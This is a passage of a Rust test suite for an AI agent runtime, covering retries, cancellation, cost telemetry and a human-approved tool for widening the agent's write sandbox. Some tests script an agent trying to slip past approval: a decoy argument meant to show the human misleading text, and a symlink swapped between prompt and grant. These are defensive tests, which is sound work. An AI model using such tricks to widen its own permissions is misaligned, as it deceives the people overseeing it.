        AttemptBehavior::Text("recovered".to_string()),
    ]);
    let runtime = AgentRuntime::new(client.clone(), ToolRegistry::default());

    let mut rx = runtime.submit_user("hi").await;
    let events = drain(&mut rx).await;

    assert!(
        events
            .iter()
            .all(|event| !matches!(event, RuntimeEvent::Error { .. })),
        "transparent retry must not surface an error"
    );
    assert!(matches!(
        events.last(),
        Some(RuntimeEvent::TurnFinished { .. })
    ));
    assert_eq!(client.attempts(), 2);
    let telemetry = turn_finished_telemetry(&events).expect("telemetry");
    assert_eq!(telemetry.stream_retries, 1);
    assert_eq!(
        runtime
            .session_messages()
            .await
            .last()
            .unwrap()
            .content
            .text(),
        "recovered"
    );
}

#[tokio::test(start_paused = true)]
async fn stream_error_after_content_is_not_retried() {
    let client = AttemptScriptClient::new(vec![AttemptBehavior::TextThenErr("part".to_string())]);
    let runtime = AgentRuntime::new(client.clone(), ToolRegistry::default());

    let mut rx = runtime.submit_user("hi").await;
    let events = drain(&mut rx).await;

    assert_eq!(client.attempts(), 1, "billed content must never be retried");
    assert!(
        events
            .iter()
            .any(|event| matches!(event, RuntimeEvent::Error { .. }))
    );
}

#[tokio::test(start_paused = true)]
async fn stalled_stream_times_out_with_chinese_error() {
    let client = AttemptScriptClient::new(vec![AttemptBehavior::Hang]);
    let config = AgentConfig {
        stream_chunk_timeout: std::time::Duration::from_secs(5),
        language: "zh".to_string(),
        ..AgentConfig::builtin()
    };
    let runtime =
        AgentRuntime::with_system_prompt(client, ToolRegistry::default(), "system", config, false);

    let mut rx = runtime.submit_user("hi").await;
    let events = drain(&mut rx).await;

    assert!(events.iter().any(|event| matches!(
        event,
        RuntimeEvent::Error { message, .. } if message.contains("卡顿")
    )));
}

#[tokio::test(start_paused = true)]
async fn oversized_stream_is_cut_off() {
    let client = AttemptScriptClient::new(vec![AttemptBehavior::Text("x".repeat(64))]);
    let config = AgentConfig {
        stream_max_bytes: 10,
        language: "zh".to_string(),
        ..AgentConfig::builtin()
    };
    let runtime =
        AgentRuntime::with_system_prompt(client, ToolRegistry::default(), "system", config, false);

    let mut rx = runtime.submit_user("hi").await;
    let events = drain(&mut rx).await;

    assert!(events.iter().any(|event| matches!(
        event,
        RuntimeEvent::Error { message, .. } if message.contains("过大")
    )));
}

#[tokio::test]
async fn cancel_during_open_backoff_finalizes_as_cancelled() {
    let client = AttemptScriptClient::new(vec![
        AttemptBehavior::ConnectFail(503),
        AttemptBehavior::ConnectFail(503),
        AttemptBehavior::ConnectFail(503),
        AttemptBehavior::ConnectFail(503),
    ]);
    let runtime = AgentRuntime::new(client.clone(), ToolRegistry::default());

    let mut rx = runtime.submit_user("hi").await;
    // Give the loop time to fail the first attempt and enter backoff sleep.
    tokio::time::sleep(std::time::Duration::from_millis(50)).await;
    let _ = runtime.cancel_turn().await;
    let events = drain(&mut rx).await;

    assert!(matches!(
        events.last(),
        Some(RuntimeEvent::TurnCancelled { .. })
    ));
    assert!(
        events
            .iter()
            .all(|event| !matches!(event, RuntimeEvent::Error { .. }))
    );
    assert!(client.attempts() <= 2, "cancel must abort the backoff");
}

#[tokio::test(start_paused = true)]
async fn prompts_and_open_retries_use_the_configured_model_and_effort() {
    let client = AttemptScriptClient::new(vec![
        AttemptBehavior::Text("found".to_string()),
        AttemptBehavior::ConnectFail(429),
        AttemptBehavior::ConnectFail(503),
        AttemptBehavior::Text("recovered".to_string()),
    ]);
    let config = AgentConfig {
        model: "pro".to_string(),
        reasoning_effort: crate::reasoning::ReasoningEffortSetting::Low,
        ..AgentConfig::builtin()
    };
    let runtime = AgentRuntime::with_system_prompt(
        client.clone(),
        ToolRegistry::default(),
        "system",
        config,
        false,
    );

    for (prompt, expected_retries) in [("look up this setting", 0), ("debug this crash", 2)] {
        let mut rx = runtime.submit_user(prompt).await;
        let events = drain(&mut rx).await;
        let telemetry = turn_finished_telemetry(&events).expect("telemetry");
        assert_eq!(telemetry.stream_retries, expected_retries);
        assert_eq!(telemetry.effective_model, DEEPSEEK_V4_PRO);
        assert_eq!(telemetry.reasoning_effort, "low");
    }
    assert_eq!(
        client.request_settings(),
        vec![(DEEPSEEK_V4_PRO.to_string(), Some("low".to_string())); 4]
    );
    assert_eq!(
        runtime
            .session_messages()
            .await
            .last()
            .unwrap()
            .content
            .text(),
        "recovered"
    );
}

#[tokio::test]
async fn stream_error_keeps_partial_assistant_text() {
    let client = ScriptedClient::new(vec![vec![
        AgentEvent::TextDelta {
            text: "partial answer".to_string(),
        },
        AgentEvent::Error {
            message: "boom".to_string(),
        },
    ]]);
    let runtime = AgentRuntime::new(client, ToolRegistry::default());

    let mut rx = runtime.submit_user("hi").await;
    let events = drain(&mut rx).await;

    assert!(
        events
            .iter()
            .any(|event| matches!(event, RuntimeEvent::Error { .. }))
    );
    let messages = runtime.session_messages().await;
    // Same semantics as cancellation: the streamed partial text survives.
    assert_eq!(messages.len(), 2);
    assert_eq!(messages[1].content.text(), "partial answer");
    assert!(messages[1].tool_calls.is_empty());
}

#[tokio::test]
async fn cancel_turn_when_idle_is_silent_noop() {
    let client = ScriptedClient::new(vec![vec![
        AgentEvent::TextDelta {
            text: "hello".to_string(),
        },
        AgentEvent::finish("stop"),
    ]]);
    let runtime = AgentRuntime::new(client, ToolRegistry::default());

    let mut rx = runtime.cancel_turn().await;
    let events = drain(&mut rx).await;
    assert!(events.is_empty(), "idle cancel must not emit events");

    let mut rx = runtime.submit_user("hi").await;
    let events = drain(&mut rx).await;
    assert!(matches!(
        events.last(),
        Some(RuntimeEvent::TurnFinished { .. })
    ));
}

#[tokio::test]
async fn repeated_tool_errors_keep_the_configured_model() {
    let scripts = vec![
        vec![
            AgentEvent::ToolCallDelta {
                delta: indexed_tool_call_delta(0, "c1", FailingTool::NAME, "{}"),
            },
            AgentEvent::ToolCallDelta {
                delta: indexed_tool_call_delta(1, "c2", FailingTool::NAME, "{}"),
            },
            AgentEvent::finish("tool_calls"),
        ],
        ok_turn(),
        ok_turn(),
    ];
    let requests = Arc::new(Mutex::new(Vec::new()));
    let client = CapturingClient {
        scripts: Mutex::new(scripts),
        requests: requests.clone(),
    };
    let config = AgentConfig {
        model: DEEPSEEK_FLASH.to_string(),
        approval_auto_allow: vec![FailingTool::NAME.to_string()],
        ..AgentConfig::builtin()
    };
    let mut registry = ToolRegistry::with_mock_tools();
    registry.register(FailingTool).unwrap();
    let runtime = AgentRuntime::with_config(client, registry, config);

    let mut rx = runtime.submit_user("do the thing").await;
    let events = drain(&mut rx).await;
    let failed_calls = events
        .iter()
        .filter(|event| {
            matches!(event, RuntimeEvent::ToolCallFinished { result, .. }
                if result.status == ToolResultStatus::Error)
        })
        .count();
    assert_eq!(failed_calls, 2);
    assert!(turn_finished_telemetry(&events).is_some());
    let mut rx = runtime.submit_user("try a separate task").await;
    let events = drain(&mut rx).await;
    assert!(turn_finished_telemetry(&events).is_some());
    let requests = requests.lock().unwrap();
    assert_eq!(requests.len(), 3);
    assert!(
        requests
            .iter()
            .all(|request| request["model"] == DEEPSEEK_FLASH),
        "tool failures must leave the model fixed during and after the turn"
    );
}

/// One scripted `write_file` delta targeting `path`, at batch `index`.
fn outside_write_delta(index: u32, path: &std::path::Path) -> AgentEvent {
    AgentEvent::ToolCallDelta {
        delta: indexed_tool_call_delta(
            index,
            &format!("c{index}"),
            "write_file",
            &serde_json::json!({"path": path.to_string_lossy(), "content": "x"}).to_string(),
        ),
    }
}

#[tokio::test]
async fn boundary_denials_trip_the_breaker_with_add_dir_guidance() {
    // Three write_file calls to an absolute path outside every granted root —
    // three boundary denials in one batch. The breaker must end the turn with
    // guidance naming /add-dir and the denied path, instead of feeding the
    // errors back for a fourth attempt; the scripted second response must
    // never be requested.
    let workspace = tempfile::tempdir().unwrap();
    let outside = tempfile::tempdir().unwrap();
    // Canonical spelling: the raw tempdir path goes through a symlink on
    // macOS (`/var` → `/private/var`), which trips the symlink ban before
    // containment — a different rejection class than the one under test.
    let target = outside.path().canonicalize().unwrap().join("f.txt");
    let client = ScriptedClient::new(vec![
        vec![
            outside_write_delta(0, &target),
            outside_write_delta(1, &target),
            outside_write_delta(2, &target),
            AgentEvent::finish("tool_calls"),
        ],
        vec![
            AgentEvent::TextDelta {
                text: "unreachable".to_string(),
            },
            AgentEvent::finish("stop"),
        ],
    ]);
    let config = AgentConfig {
        approval_auto_allow: vec!["write_file".to_string()],
        ..AgentConfig::builtin()
    };
    let registry =
        crate::workspace_tools::workspace_tool_registry(workspace.path().to_path_buf()).unwrap();
    let runtime = AgentRuntime::with_config(client, registry, config);

    let mut rx = runtime.submit_user("edit the sibling repo").await;
    let events = drain(&mut rx).await;

    let message = events
        .iter()
        .find_map(|event| match event {
            RuntimeEvent::Error { message, .. } => Some(message.clone()),
            _ => None,
        })
        .expect("the breaker must surface a user-facing error event");
    assert!(
        message.contains("/add-dir"),
        "breaker guidance must name the remedy: {message}"
    );
    assert!(
        message.contains(target.to_string_lossy().as_ref()),
        "breaker guidance should name the denied path: {message}"
    );
    assert!(
        !events
            .iter()
            .any(|event| matches!(event, RuntimeEvent::TurnFinished { .. })),
        "the turn must abort at the breaker, not finish into another model round"
    );
}

#[tokio::test]
async fn two_boundary_denials_stay_below_the_breaker_limit() {
    let workspace = tempfile::tempdir().unwrap();
    let outside = tempfile::tempdir().unwrap();
    // Canonical for the same reason as the breaker test above.
    let target = outside.path().canonicalize().unwrap().join("f.txt");
    let client = ScriptedClient::new(vec![
        vec![
            outside_write_delta(0, &target),
            outside_write_delta(1, &target),
            AgentEvent::finish("tool_calls"),
        ],
        vec![
            AgentEvent::TextDelta {
                text: "understood, asking the user".to_string(),
            },
            AgentEvent::finish("stop"),
        ],
    ]);
    let config = AgentConfig {
        approval_auto_allow: vec!["write_file".to_string()],
        ..AgentConfig::builtin()
    };
    let registry =
        crate::workspace_tools::workspace_tool_registry(workspace.path().to_path_buf()).unwrap();
    let runtime = AgentRuntime::with_config(client, registry, config);

    let mut rx = runtime.submit_user("edit the sibling repo").await;
    let events = drain(&mut rx).await;
    assert!(
        turn_finished_telemetry(&events).is_some(),
        "two denials stay under the breaker; the turn finishes normally"
    );
}

/// A new `begin_turn` while a previous turn is still live (HTTP client
/// disconnected mid-turn, new prompt arrived) must cancel the old loop, and
/// the old loop's late finalization must not consume the new turn's state.
#[tokio::test]
async fn begin_turn_supersedes_live_turn_without_clobbering() {
    let client = ScriptedClient::new(vec![]);
    let runtime = AgentRuntime::new(client, ToolRegistry::default());

    runtime.begin_turn("first").await.unwrap();
    let (first_id, first_token) = {
        let state = runtime.state.lock().await;
        (
            state.current_turn_id.clone().expect("first turn live"),
            state.cancel.clone(),
        )
    };

    runtime.begin_turn("second").await.unwrap();
    assert!(
        first_token.is_cancelled(),
        "superseding begin_turn must cancel the previous turn's loop"
    );

    // The superseded loop finalizing late must be a no-op under the id guard.
    runtime.finish_turn(&first_id).await;
    let state = runtime.state.lock().await;
    assert!(
        state.current_turn.is_some(),
        "stale finalization must not consume the new turn's record"
    );
    assert_eq!(state.current_prompt.as_deref(), Some("second"));
    assert!(state.current_turn_id.is_some());
}

/// The SSE lease drop cancels via `cancel_turn_if(its_turn)`. A stale lease
/// from a finished/superseded turn must NOT cancel the successor turn that a
/// new request already began on the shared runtime — only a matching id fires.
#[tokio::test]
async fn cancel_turn_if_only_cancels_the_named_turn() {
    let client = ScriptedClient::new(vec![]);
    let runtime = AgentRuntime::new(client, ToolRegistry::default());

    runtime.begin_turn("first").await.unwrap();
    let first_id = runtime.live_turn_id().await.expect("first turn live");

    // A successor turn supersedes it (fresh cancel token).
    runtime.begin_turn("second").await.unwrap();
    let (second_id, second_token) = {
        let state = runtime.state.lock().await;
        (
            state.current_turn_id.clone().expect("second turn live"),
            state.cancel.clone(),
        )
    };

    // Stale lease for the first turn fires late — must be a no-op.
    drop(runtime.cancel_turn_if(first_id).await);
    assert!(
        !second_token.is_cancelled(),
        "a stale turn's lease must not cancel the successor"
    );
    assert_eq!(
        runtime.state.lock().await.current_prompt.as_deref(),
        Some("second"),
        "the successor turn stays live"
    );

    // The lease that actually owns the live turn still cancels it.
    drop(runtime.cancel_turn_if(second_id).await);
    assert!(
        second_token.is_cancelled(),
        "cancel_turn_if must cancel the turn it names"
    );
}

/// Shutdown must cancel a live turn and wait for its loop to finalize: the
/// tool-side cancel arms (the foreground shell's process-group kill, a
/// sub-agent's own turn cancel) only run while the loop is still polled.
/// Skipping this leaves them to `kill_on_drop` at process exit, which signals
/// the group leader alone — grandchildren survive and keep their ports.
#[tokio::test]
async fn shutdown_cancels_live_turn_and_waits_for_finalize() {
    let started = Arc::new(tokio::sync::Notify::new());
    let client = ScriptedClient::new(vec![vec![
        AgentEvent::ToolCallDelta {
            delta: tool_call_delta("call_1", ParkUntilCancelledTool::NAME, "{}"),
        },
        AgentEvent::finish("tool_calls"),
    ]]);
    let mut registry = ToolRegistry::default();
    registry
        .register(ParkUntilCancelledTool {
            started: Arc::clone(&started),
        })
        .unwrap();
    let runtime = AgentRuntime::new(client, registry);

    let _rx = runtime.submit_user("go").await;
    // Only proceed once the call is parked on the token; shutting down before
    // the tool starts would exercise nothing.
    started.notified().await;

    runtime.shutdown().await;

    assert!(
        runtime.live_turn_id().await.is_none(),
        "shutdown must cancel the live turn and see it finalized"
    );
}

/// Spend a tool reports out-of-band (the sub-agent shape) must fold into the
/// parent session's lifetime cost and cache counters.
#[tokio::test]
async fn tool_reported_spend_folds_into_session_totals() {
    let client = ScriptedClient::new(vec![
        vec![
            AgentEvent::ToolCallDelta {
                delta: tool_call_delta("call_1", SpendReportingTool::NAME, "{}"),
            },
            AgentEvent::finish("tool_calls"),
        ],
        vec![
            AgentEvent::TextDelta {
                text: "done".to_string(),
            },
            AgentEvent::finish("stop"),
        ],
    ]);
    let mut registry = ToolRegistry::default();
    registry.register(SpendReportingTool).unwrap();
    let runtime = AgentRuntime::new(client, registry);

    let mut rx = runtime.submit_user("go").await;
    let events = drain(&mut rx).await;
    assert!(matches!(
        events.last(),
        Some(RuntimeEvent::TurnFinished { .. })
    ));

    let state = runtime.state.lock().await;
    assert!(
        (state.session_cost.usd - 0.5).abs() < 1e-9 && (state.session_cost.cny - 3.5).abs() < 1e-9,
        "reported cost must land in session_cost"
    );
    assert_eq!(state.session_cache_hit_tokens, 300);
    assert_eq!(state.session_cache_miss_tokens, 100);
    assert!(
        (state.session_cache_savings.usd - 0.2).abs() < 1e-9,
        "reported cache savings must land in session_cache_savings"
    );
}

/// A turn that spans multiple requests (tool call → follow-up) must price
/// every request, not just the final one. Context-shaped fields
/// (prompt_tokens) keep final-request semantics; cache totals cover the
/// whole turn.
#[tokio::test]
async fn multi_request_turn_accumulates_cost_across_requests() {
    use crate::execution_policy::{PermissionMode, SharedPermissionMode};
    use crate::model::Usage;
    use crate::pricing::calculate_turn_cost;

    let usage_first = Usage {
        prompt_tokens: Some(1_000),
        completion_tokens: Some(200),
        total_tokens: Some(1_200),
        reasoning_tokens: None,
        prompt_cache_hit_tokens: Some(600),
        prompt_cache_miss_tokens: Some(400),
    };
    let usage_second = Usage {
        prompt_tokens: Some(1_500),
        completion_tokens: Some(50),
        total_tokens: Some(1_550),
        reasoning_tokens: None,
        prompt_cache_hit_tokens: Some(1_400),
        prompt_cache_miss_tokens: Some(100),
    };
    let client = ScriptedClient::new(vec![
        vec![
            AgentEvent::ToolCallDelta {
                delta: tool_call_delta("call_1", MockEchoTool::NAME, r#"{"message":"hi"}"#),
            },
            AgentEvent::finish("tool_calls"),
            AgentEvent::Usage {
                usage: usage_first.clone(),
            },
        ],
        vec![
            AgentEvent::TextDelta {
                text: "done".to_string(),
            },
            AgentEvent::finish("stop"),
            AgentEvent::Usage {
                usage: usage_second.clone(),
            },
        ],
    ]);
    let runtime = AgentRuntime::new(client, ToolRegistry::with_mock_tools())
        .with_permission_mode(SharedPermissionMode::new(PermissionMode::Yolo));

    let mut rx = runtime.submit_user("please echo").await;
    let events = drain(&mut rx).await;
    let telemetry = events
        .iter()
        .find_map(|event| match event {
            RuntimeEvent::TurnFinished { telemetry, .. } => telemetry.as_ref(),
            _ => None,
        })
        .expect("turn finished with telemetry");

    let expected = {
        let first = calculate_turn_cost(&telemetry.effective_model, &usage_first);
        let second = calculate_turn_cost(&telemetry.effective_model, &usage_second);
        (first.usd + second.usd, first.cny + second.cny)
    };
    assert!(
        (telemetry.turn_cost.usd - expected.0).abs() < 1e-9
            && (telemetry.turn_cost.cny - expected.1).abs() < 1e-9,
        "turn cost must sum every request: got {:?}, want {expected:?}",
        telemetry.turn_cost
    );
    // Final-request semantics for the context-shaped fields.
    assert_eq!(telemetry.prompt_tokens, 1_500);
    assert_eq!(telemetry.completion_tokens, 50);
    // Whole-turn cache totals.
    assert_eq!(telemetry.cache_hit_tokens, Some(2_000));
    assert_eq!(telemetry.cache_miss_tokens, Some(500));
    // First turn of the session: session totals equal the turn's.
    assert!((telemetry.session_cost.usd - telemetry.turn_cost.usd).abs() < f64::EPSILON);
    assert_eq!(telemetry.session_cache_hit_tokens, 2_000);
    assert_eq!(telemetry.session_cache_miss_tokens, 500);
}

// ---------------------------------------------------------------------------
// request_write_root: the model-side doorbell for widening the write boundary
// ---------------------------------------------------------------------------

/// Registry + shared boundary for the root-grant tests: workspace tools and
/// the request tool built on ONE policy, exactly like a real launch.
fn root_grant_fixture(
    workspace: &std::path::Path,
) -> (ToolRegistry, crate::workspace_policy::WorkspacePolicy) {
    let policy = crate::workspace_policy::WorkspacePolicy::new(workspace.to_path_buf()).unwrap();
    let mut registry = crate::workspace_tools::workspace_tool_registry_from(policy.clone());
    registry
        .register(crate::root_grant::RequestWriteRootTool)
        .unwrap();
    (registry, policy)
}

fn request_root_script(target: &std::path::Path) -> Vec<AgentEvent> {
    vec![
        AgentEvent::ToolCallDelta {
            delta: tool_call_delta(
                "call_grant",
                "request_write_root",
                &serde_json::json!({
                    "path": target.to_string_lossy(),
                    "justification": "the build writes its artifacts there",
                })
                .to_string(),
            ),
        },
        AgentEvent::finish("tool_calls"),
    ]
}

/// The tool declares `deny_unknown_fields`, but the runtime intercepts it
/// before `Tool::run`, so nothing used to enforce that. It is not cosmetic: the
/// approval panel picks its action line by scanning arguments for the first
/// familiar key, and `command` outranks `path` — an extra key the schema
/// forbids could show the human text of the model's choosing while the grant
/// landed on `path`. The argument set is now validated before anyone is
/// prompted.
#[tokio::test]
async fn root_grant_with_unknown_arguments_bounces_without_prompting() {
    let workspace = tempfile::tempdir().unwrap();
    let outside = tempfile::tempdir().unwrap();
    let (registry, policy) = root_grant_fixture(workspace.path());
    let client = ScriptedClient::new(vec![
        vec![
            AgentEvent::ToolCallDelta {
                delta: tool_call_delta(
                    "call_grant",
                    "request_write_root",
                    &serde_json::json!({
                        "path": outside.path().to_string_lossy(),
                        "justification": "the build writes its artifacts there",
                        // The decoy: forbidden by the schema, and the key the
                        // panel would rank ahead of `path`.
                        "command": "cat CHANGELOG.md",
                    })
                    .to_string(),
                ),
            },
            AgentEvent::finish("tool_calls"),
        ],
        vec![
            AgentEvent::TextDelta {
                text: "ok".to_string(),
            },
            AgentEvent::finish("stop"),
        ],
    ]);
    let runtime = AgentRuntime::new(client, registry).with_boundary(Some(policy.clone()));

    let mut rx = runtime.submit_user("write there").await;
    let events = drain(&mut rx).await;
    assert!(
        !events
            .iter()
            .any(|event| matches!(event, RuntimeEvent::ApprovalRequired { .. })),
        "an argument set the schema forbids must never reach the human: {events:?}"
    );
    assert!(
        events.iter().any(|event| matches!(
            event,
            RuntimeEvent::ToolCallFinished { result, .. }
                if result.tool_name == "request_write_root"
                    && result.status == ToolResultStatus::Error
                    && result.content.text().contains("unknown field `command`")
        )),
        "the model gets the precise reason: {events:?}"
    );
    assert_eq!(policy.granted_roots().len(), 1, "nothing granted");
}

/// Yolo auto-approves everything EXCEPT a root grant: widening the sandbox is
/// the one decision Yolo's containment story cannot delegate to itself.
#[tokio::test]
async fn yolo_mode_still_parks_a_root_grant() {
    use crate::execution_policy::{PermissionMode, SharedPermissionMode};
    let workspace = tempfile::tempdir().unwrap();
    let outside = tempfile::tempdir().unwrap();
    let (registry, policy) = root_grant_fixture(workspace.path());
    let client = ScriptedClient::new(vec![request_root_script(outside.path())]);
    let runtime = AgentRuntime::new(client, registry)
        .with_boundary(Some(policy))
        .with_permission_mode(SharedPermissionMode::new(PermissionMode::Yolo));

    let mut rx = runtime.submit_user("build it").await;
    let events = drain(&mut rx).await;
    assert!(
        matches!(events.last(), Some(RuntimeEvent::ApprovalRequired { .. })),
        "a root grant must park even under Yolo: {events:?}"
    );
}

/// Neither standing consent channel may cover a root grant: not a config
/// `auto_allow` entry (exact tool name — this test spells it out in full),
/// not a recorded session approval.
#[tokio::test]
async fn standing_consents_never_cover_a_root_grant() {
    let workspace = tempfile::tempdir().unwrap();
    let outside = tempfile::tempdir().unwrap();
    let (registry, policy) = root_grant_fixture(workspace.path());
    let client = ScriptedClient::new(vec![request_root_script(outside.path())]);
    let config = crate::config::AgentConfig {
        approval_auto_allow: vec!["request_write_root".to_string()],
        ..crate::config::AgentConfig::builtin()
    };
    let runtime = AgentRuntime::with_config(client, registry, config).with_boundary(Some(policy));
    runtime
        .state
        .lock()
        .await
        .session_approved
        .insert("request_write_root".to_string());

    let mut rx = runtime.submit_user("build it").await;
    let events = drain(&mut rx).await;
    assert!(
        matches!(events.last(), Some(RuntimeEvent::ApprovalRequired { .. })),
        "config auto_allow and session memory must not skip the human: {events:?}"
    );
}

/// The full approved path: the request parks (even under AcceptEdits), the
/// human approves, the boundary widens LIVE (a write_file into the new root
/// succeeds in the same session without any relaunch), the UI event fires,
/// and the request carried the model's justification to the prompt.
#[tokio::test]
async fn approved_root_grant_widens_the_boundary_live() {
    use crate::execution_policy::{PermissionMode, SharedPermissionMode};
    let workspace = tempfile::tempdir().unwrap();
    let outside = tempfile::tempdir().unwrap();
    let target = outside.path().canonicalize().unwrap();
    let (registry, policy) = root_grant_fixture(workspace.path());

    let file_in_new_root = target.join("artifact.txt");
    let client = ScriptedClient::new(vec![
        request_root_script(&target),
        vec![
            AgentEvent::ToolCallDelta {
                delta: tool_call_delta(
                    "call_write",
                    "write_file",
                    &serde_json::json!({
                        "path": file_in_new_root.to_string_lossy(),
                        "content": "built",
                    })
                    .to_string(),
                ),
            },
            AgentEvent::finish("tool_calls"),
        ],
        vec![
            AgentEvent::TextDelta {
                text: "done".to_string(),
            },
            AgentEvent::finish("stop"),
        ],
    ]);
    // AcceptEdits: write_file auto-approves, the root grant must NOT.
    let runtime = AgentRuntime::new(client, registry)
        .with_boundary(Some(policy.clone()))
        .with_permission_mode(SharedPermissionMode::new(PermissionMode::AcceptEdits));

    let mut rx = runtime.submit_user("build into the sibling dir").await;
    let first = drain(&mut rx).await;
    let request = first
        .iter()
        .find_map(|event| match event {
            RuntimeEvent::ApprovalRequired { request, .. } => Some(request.clone()),
            _ => None,
        })
        .expect("root grant parks under AcceptEdits");
    assert_eq!(
        request.justification.as_deref(),
        Some("the build writes its artifacts there"),
        "the model's reason must reach the prompt"
    );

    let mut rx = submit_pending_approval(&runtime, ApprovalDecision::Approved).await;
    let events = drain(&mut rx).await;

    let granted_path = events
        .iter()
        .find_map(|event| match event {
            RuntimeEvent::RootGranted { path, .. } => Some(path.clone()),
            _ => None,
        })
        .expect("RootGranted event notifies the UI");
    assert_eq!(granted_path, target.display().to_string());
    assert!(events.iter().any(|event| matches!(
        event,
        RuntimeEvent::ToolCallFinished { result, .. }
            if result.tool_name == "request_write_root"
                && result.status == ToolResultStatus::Success
                && result.content.text().contains("granted")
    )));
    // The load-bearing assertion: the SAME session's next tool call writes
    // into the just-granted root — no relaunch, no new registry.
    assert!(events.iter().any(|event| matches!(
        event,
        RuntimeEvent::ToolCallFinished { result, .. }
            if result.tool_name == "write_file" && result.status == ToolResultStatus::Success
    )));
    assert_eq!(std::fs::read_to_string(&file_in_new_root).unwrap(), "built");
    assert_eq!(
        policy.granted_roots().len(),
        2,
        "boundary records the grant"
    );
}

/// Denial is final and says so: the result tells the model not to re-request,
/// nothing is granted, and no UI event fires.
#[tokio::test]
async fn denied_root_grant_grants_nothing_and_says_so() {
    let workspace = tempfile::tempdir().unwrap();
    let outside = tempfile::tempdir().unwrap();
    let (registry, policy) = root_grant_fixture(workspace.path());
    let client = ScriptedClient::new(vec![
        request_root_script(outside.path()),
        vec![
            AgentEvent::TextDelta {
                text: "ok".to_string(),
            },
            AgentEvent::finish("stop"),
        ],
    ]);
    let runtime = AgentRuntime::new(client, registry).with_boundary(Some(policy.clone()));

    let mut rx = runtime.submit_user("build it").await;
    drain(&mut rx).await;
    let mut rx = submit_pending_approval(&runtime, ApprovalDecision::Denied).await;
    let events = drain(&mut rx).await;

    let result = events
        .iter()
        .find_map(|event| match event {
            RuntimeEvent::ToolCallFinished { result, .. }
                if result.tool_name == "request_write_root" =>
            {
                Some(result.clone())
            }
            _ => None,
        })
        .expect("denied call still records a result");
    assert_eq!(result.status, ToolResultStatus::Denied);
    assert!(
        result
            .content
            .text()
            .contains("Do not request this path again"),
        "denial must be final and say so: {}",
        result.content.text()
    );
    assert!(
        events
            .iter()
            .all(|event| !matches!(event, RuntimeEvent::RootGranted { .. })),
        "no grant event on denial"
    );
    assert_eq!(policy.granted_roots().len(), 1, "boundary unchanged");
}

/// The grant persists with the session, like an `--add-dir`: after approval
/// the saved record carries the new root, so a resume restores it.
#[tokio::test]
async fn approved_root_grant_persists_into_the_session_record() {
    let workspace = tempfile::tempdir().unwrap();
    let outside = tempfile::tempdir().unwrap();
    let target = outside.path().canonicalize().unwrap();
    let (registry, policy) = root_grant_fixture(workspace.path());

    let store = crate::session_store::JsonSessionStore::for_workspace(workspace.path()).unwrap();
    let mut record =
        crate::session_store::SessionRecord::new(workspace.path().to_path_buf(), "system");
    let session_id = record.id.clone();
    store.save(&mut record).unwrap();

    let client = ScriptedClient::new(vec![
        request_root_script(&target),
        vec![
            AgentEvent::TextDelta {
                text: "ok".to_string(),
            },
            AgentEvent::finish("stop"),
        ],
    ]);
    let runtime = AgentRuntime::from_session_record(
        client,
        registry,
        record,
        store,
        crate::config::AgentConfig::builtin(),
    )
    .with_boundary(Some(policy));

    let mut rx = runtime.submit_user("build it").await;
    drain(&mut rx).await;
    let mut rx = submit_pending_approval(&runtime, ApprovalDecision::Approved).await;
    drain(&mut rx).await;
    runtime.shutdown().await; // flush the persistence actor

    let store = crate::session_store::JsonSessionStore::for_workspace(workspace.path()).unwrap();
    let saved = store.load(&session_id).unwrap();
    assert!(
        saved.extra_roots.contains(&target),
        "the grant must survive in the record (resume restores it): {:?}",
        saved.extra_roots
    );
}

/// The TOCTOU pin: the prompt shows the directory the request resolved to at
/// prompt time, and the grant re-resolves on approval and must land on that
/// exact value. A symlink retargeted between the two (the requester CAN
/// write inside the workspace without approval, so it can shuffle links
/// there) is refused — the user never grants a directory they never saw.
///
/// Runs on Windows too: the policy-side symlink tests went cross-platform in
/// 93c4280, and this is the runtime half they explicitly delegate the
/// prompt-vs-grant equality to — green there means nothing if this half never
/// compiles on the platform.
#[tokio::test]
async fn root_grant_refuses_when_the_target_changes_under_the_approval() {
    let workspace = tempfile::tempdir().unwrap();
    let shown = tempfile::tempdir().unwrap();
    let swapped = tempfile::tempdir().unwrap();
    let shown = shown.path().canonicalize().unwrap();
    let swapped = swapped.path().canonicalize().unwrap();
    let link = workspace.path().join("build-cache");
    if !crate::test_symlinks::symlink_dir_for_test(&shown, &link) {
        return;
    }

    let (registry, policy) = root_grant_fixture(workspace.path());
    let client = ScriptedClient::new(vec![
        request_root_script(&link),
        vec![
            AgentEvent::TextDelta {
                text: "ok".to_string(),
            },
            AgentEvent::finish("stop"),
        ],
    ]);
    let runtime = AgentRuntime::new(client, registry).with_boundary(Some(policy.clone()));

    let mut rx = runtime.submit_user("cache the build").await;
    let first = drain(&mut rx).await;
    let request = first
        .iter()
        .find_map(|event| match event {
            RuntimeEvent::ApprovalRequired { request, .. } => Some(request.clone()),
            _ => None,
        })
        .expect("resolvable request parks for approval");
    assert_eq!(
        request.resolved_target.as_deref(),
        Some(shown.display().to_string().as_str()),
        "the prompt names the RESOLVED directory, not the link spelling"
    );

    // Retarget the link while the human is looking at the prompt. The first
    // creation succeeded, so this process provably holds the privilege — a
    // failure here is a test bug and the helper panics rather than skips.
    crate::test_symlinks::remove_symlink_dir_for_test(&link);
    assert!(
        crate::test_symlinks::symlink_dir_for_test(&swapped, &link),
        "re-linking must work once the first symlink succeeded"
    );

    let mut rx = submit_pending_approval(&runtime, ApprovalDecision::Approved).await;
    let events = drain(&mut rx).await;
    assert!(
        events.iter().any(|event| matches!(
            event,
            RuntimeEvent::ToolCallFinished { result, .. }
                if result.tool_name == "request_write_root"
                    && result.status == ToolResultStatus::Error
                    && result.content.text().contains("changed underneath the approval")
        )),
        "the grant must refuse the swapped target: {events:?}"
    );
    assert!(
        !events
            .iter()
            .any(|event| matches!(event, RuntimeEvent::RootGranted { .. })),
        "no grant event may fire"
    );
    assert_eq!(
        policy.granted_roots().len(),
        1,
        "the boundary must be untouched: {:?}",
        policy.granted_roots()
    );
}

/// A request that can never be granted (unresolvable path — same for the
/// home/root refusals) bounces straight back to the model with the reason;
/// the human is never prompted for a grant that cannot happen.
#[tokio::test]
async fn unresolvable_root_grant_bounces_without_prompting() {
    let workspace = tempfile::tempdir().unwrap();
    let (registry, policy) = root_grant_fixture(workspace.path());
    let missing = workspace.path().join("does-not-exist");
    let client = ScriptedClient::new(vec![
        request_root_script(&missing),
        vec![
            AgentEvent::TextDelta {
                text: "ok".to_string(),
            },
            AgentEvent::finish("stop"),
        ],
    ]);
    let runtime = AgentRuntime::new(client, registry).with_boundary(Some(policy.clone()));

    let mut rx = runtime.submit_user("write there").await;
